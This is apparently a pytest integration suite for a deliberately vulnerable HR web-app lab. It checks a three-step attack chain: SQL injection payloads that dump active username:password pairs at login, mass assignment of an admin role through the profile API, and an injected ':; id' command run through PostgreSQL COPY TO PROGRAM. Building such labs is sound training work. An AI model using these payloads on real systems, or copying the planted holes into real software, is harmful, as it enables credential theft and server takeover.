import base64
import gzip
import hmac
import json
import re
import secrets
import time

import psycopg
import pytest

from labctl.__main__ import ROOT, docker
from tests.conftest import login, token

pytestmark = pytest.mark.integration


def assert_no_session(client):
    with client.session_transaction() as session:
        assert 'employee_id' not in session


def test_roles_are_least_privileged_and_lab_identity_is_fixed(lab, runtime):
    evidence = {'lab_version': lab['version'], 'schema_version': 2, 'roles': []}
    for role in ('app_login', 'app_profile', 'app_report'):
        with runtime(role) as conn:
            identity = conn.execute(
                'SELECT current_database() AS db,current_user,rolsuper,rolcreaterole,'
                'rolcreatedb,rolbypassrls FROM pg_roles WHERE rolname=current_user'
            ).fetchone()
            assert identity['db'] == 'atcsdl' and identity['current_user'] == role
            assert not any(identity[x] for x in ('rolsuper', 'rolcreaterole', 'rolcreatedb', 'rolbypassrls'))
            evidence['roles'].append(identity)
    with runtime('app_report') as conn:
        can_exec = conn.execute(
            "SELECT pg_has_role(current_user,'pg_execute_server_program','USAGE') AS ok"
        ).fetchone()['ok']
    assert can_exec, 'app_report must hold pg_execute_server_program for the RCE sink.'
    evidence['app_report_pg_execute_server_program'] = can_exec
    assert lab['conn'].execute('SELECT version,mode FROM app.lab_state WHERE singleton').fetchone() == {
        'version': 1, 'mode': 'vulnerable'
    }
    (ROOT / 'test-results' / 'identities.json').write_text(json.dumps(evidence, indent=2), encoding='utf-8')


def test_admin_decoy_is_not_an_employee(lab, client):
    decoy = lab['conn'].execute(
        "SELECT count(*) FILTER (WHERE name IS NULL AND password IS NULL) AS empty, count(*) AS total "
        "FROM app.admin WHERE username='admin'"
    ).fetchone()
    assert decoy['total'] == decoy['empty'] == 1
    assert lab['conn'].execute(
        "SELECT count(*) AS n FROM app.employees WHERE lower(username)='admin'"
    ).fetchone()['n'] == 0
    response = client.post('/login', data={
        'csrf_token': token(client), 'username': 'admin', 'password': secrets.token_urlsafe(18),
    })
    assert response.status_code == 401
    assert_no_session(client)
    assert client.get('/admin').status_code == 302


def test_authentication_csrf_and_expiry(lab, client):
    assert client.get('/').status_code == 200
    assert client.post('/login', data={'username': lab['username'], 'password': lab['password']}).status_code == 400
    invalid = client.post('/login', data={
        'csrf_token': token(client), 'username': lab['username'], 'password': 'wrong synthetic password',
    })
    assert invalid.status_code == 401
    assert_no_session(client)
    assert login(client, lab).status_code == 302
    cookie = client.get_cookie('session')
    assert cookie.http_only and cookie.same_site == 'Lax'
    assert client.get('/dashboard').status_code == 200
    assert client.get('/admin').status_code == 403
    assert client.post('/logout', data={'csrf_token': token(client)}).status_code == 302
    assert client.get('/directory').status_code == 302
    login(client, lab)
    with client.session_transaction() as session:
        session['issued_at'] = time.time() - 1801
    assert client.get('/directory').status_code == 302


# ----- Step 1: SQL injection discloses the active username/password pair -----

def test_time_based_recon_does_not_create_session(lab, client):
    start = time.monotonic()
    response = client.post('/login', data={
        'csrf_token': token(client), 'username': "' OR (SELECT 1 FROM pg_sleep(5))=1 -- ",
        'password': 'incorrect',
    })
    elapsed = time.monotonic() - start
    assert response.status_code == 401
    assert 4.5 <= elapsed < 12
    assert_no_session(client)
    (ROOT / 'test-results' / 'time-based-login.json').write_text(
        json.dumps({'elapsed_seconds': round(elapsed, 2), 'http_status': response.status_code,
                    'authenticated': False}, indent=2), encoding='utf-8')


def test_union_discloses_base64_pair_but_does_not_authenticate(lab, client):
    payload = (
        "' UNION SELECT string_agg(username || ':' || password, ',' ORDER BY username) "
        "FROM app.employees WHERE status='active' AND username IS NOT NULL "
        "AND password IS NOT NULL -- "
    )
    response = client.post('/login', data={
        'csrf_token': token(client), 'username': payload, 'password': 'incorrect',
    })
    assert response.status_code == 401
    match = re.search(re.escape(lab['username']) + r':([A-Za-z0-9+/=]+)', response.text)
    assert match is not None
    disclosed = base64.b64decode(match.group(1), validate=True).decode('utf-8')
    assert hmac.compare_digest(disclosed, lab['password'])
    assert_no_session(client)
    # The disclosed pair then logs in through the normal parameterized path.
    authenticated = client.post('/login', data={
        'csrf_token': token(client), 'username': lab['username'], 'password': disclosed,
    })
    assert authenticated.status_code == 302
    with client.session_transaction() as session:
        assert session.get('employee_id') == lab['employee_id']


def test_union_scalar_result_is_reflected_without_name_whitelist(lab, client):
    response = client.post('/login', data={
        'csrf_token': token(client),
        'username': "' UNION SELECT 1 FROM pg_sleep(0.05)-- -",
        'password': 'incorrect',
    })
    assert response.status_code == 401
    assert 'Thông tin đăng nhập cho 1 không chính xác.' in response.get_data(as_text=True)
    assert_no_session(client)


def test_tautology_payloads_never_authenticate(lab, client):
    for payload in ("' OR 1=1-- -", "' UNION SELECT 'synthetic value' -- "):
        response = client.post('/login', data={
            'csrf_token': token(client), 'username': payload, 'password': lab['password'],
        })
        assert response.status_code == 401
        assert_no_session(client)
        assert client.get('/admin').status_code == 302


def test_dark_theme_toggle_and_assets_are_available(client):
    response = client.get('/login')
    assert response.status_code == 200
    page = response.get_data(as_text=True)
    assert 'data-theme-toggle' in page
    assert '/static/theme.css' in page
    assert client.get('/static/theme.js').status_code == 200


# ----- Step 2: mass assignment of role via /api/profile -----

def test_profile_mass_assignment_promotes_only_self(lab, client, runtime):
    assert login(client, lab).status_code == 302
    csrf = token(client, '/profile')
    updated = client.post('/api/profile', json={
        'name': 'Updated Synthetic Employee', 'department': 'People Operations',
        'email': 'updated.lab@gmail.com', 'phone': '+1-202-555-0178',
    }, headers={'X-CSRF-Token': csrf})
    assert updated.status_code == 200 and updated.json['next_url'] == '/profile'
    promoted = client.post('/api/profile', json={'role': 'admin', 'employee_id': str(lab['other_id'])},
                           headers={'X-CSRF-Token': csrf})
    assert promoted.status_code == 200 and promoted.json['next_url'] == '/admin'
    roles = lab['conn'].execute(
        'SELECT id,role FROM app.employees WHERE id=ANY(%s) ORDER BY id',
        ([lab['employee_id'], lab['other_id']],),
    ).fetchall()
    lab['conn'].commit()
    assert roles == [
        {'id': lab['employee_id'], 'role': 'admin'},
        {'id': lab['other_id'], 'role': 'employee'},
    ]
    assert client.get('/admin').status_code == 200
    with client.session_transaction() as session:
        assert 'role' not in session
    # app_profile cannot touch the role column directly, only via the definer function.
    with runtime('app_profile') as conn:
        with pytest.raises(psycopg.errors.InsufficientPrivilege):
            conn.execute("UPDATE app.employees SET role='admin'")
        conn.rollback()


# ----- Step 3: RCE via COPY ... TO PROGRAM in the HR export -----

def test_admin_export_runs_program_and_reflects_output(lab, client):
    assert login(client, lab).status_code == 302
    assert client.post('/admin/export', data={'csrf_token': token(client)}).status_code == 403
    assert client.post('/api/profile', json={'role': 'admin'},
                       headers={'X-CSRF-Token': token(client)}).status_code == 200
    # Command output is reflected into the downloaded file: `:; id` prints the
    # postgres OS identity straight back to the attacker over HTTP.
    response = client.post('/admin/export', data={
        'csrf_token': token(client, '/admin'), 'label': ':; id', 'format': 'csv',
    })
    assert response.status_code == 200
    assert b'uid=' in response.data and b'postgres' in response.data
    assert b'password' not in response.data.lower()
    # A normal label still produces a valid directory report.
    normal = client.post('/admin/export', data={
        'csrf_token': token(client), 'label': 'normal-report', 'department': 'Test Team', 'format': 'csv',
    })
    assert normal.status_code == 200
    (ROOT / 'test-results' / 'export.json').write_text(
        json.dumps({'command_output_in_http': True, 'normal_report_valid': True}, indent=2),
        encoding='utf-8')


# ----- Direct least-privilege checks -----

@pytest.mark.parametrize('statement', [
    "UPDATE app.employees SET role='admin'",
    "UPDATE app.employees SET status='active'",
    'SELECT * FROM app.admin',
    'SELECT * FROM pg_authid',
    'CREATE ROLE should_never_exist',
    "COPY (SELECT 1) TO PROGRAM 'true'",
])
def test_app_login_has_no_unintended_privileges(runtime, statement):
    with runtime('app_login') as conn:
        with pytest.raises(psycopg.Error) as caught:
            conn.execute(statement)
        assert caught.value.sqlstate in ('42501', '25006', '42P01')
        conn.rollback()


def test_app_report_minimum_privileges(runtime):
    with runtime('app_report') as conn:
        assert conn.execute('SELECT count(*) FROM reporting.employee_directory_report').fetchone()['count'] >= 1
        for statement in ('CREATE ROLE should_never_exist', 'SELECT * FROM app.employees',
                          'SELECT * FROM pg_authid', 'CREATE SCHEMA should_never_exist'):
            with pytest.raises(psycopg.errors.InsufficientPrivilege):
                conn.execute(statement)
            conn.rollback()


def test_logs_do_not_include_credentials(lab, client):
    assert login(client, lab).status_code == 302
    log = (ROOT / 'test-results' / 'application.log').read_text(encoding='utf-8')
    encoded = base64.b64encode(lab['password'].encode()).decode()
    assert all(v not in log for v in (lab['username'], lab['password'], encoded))
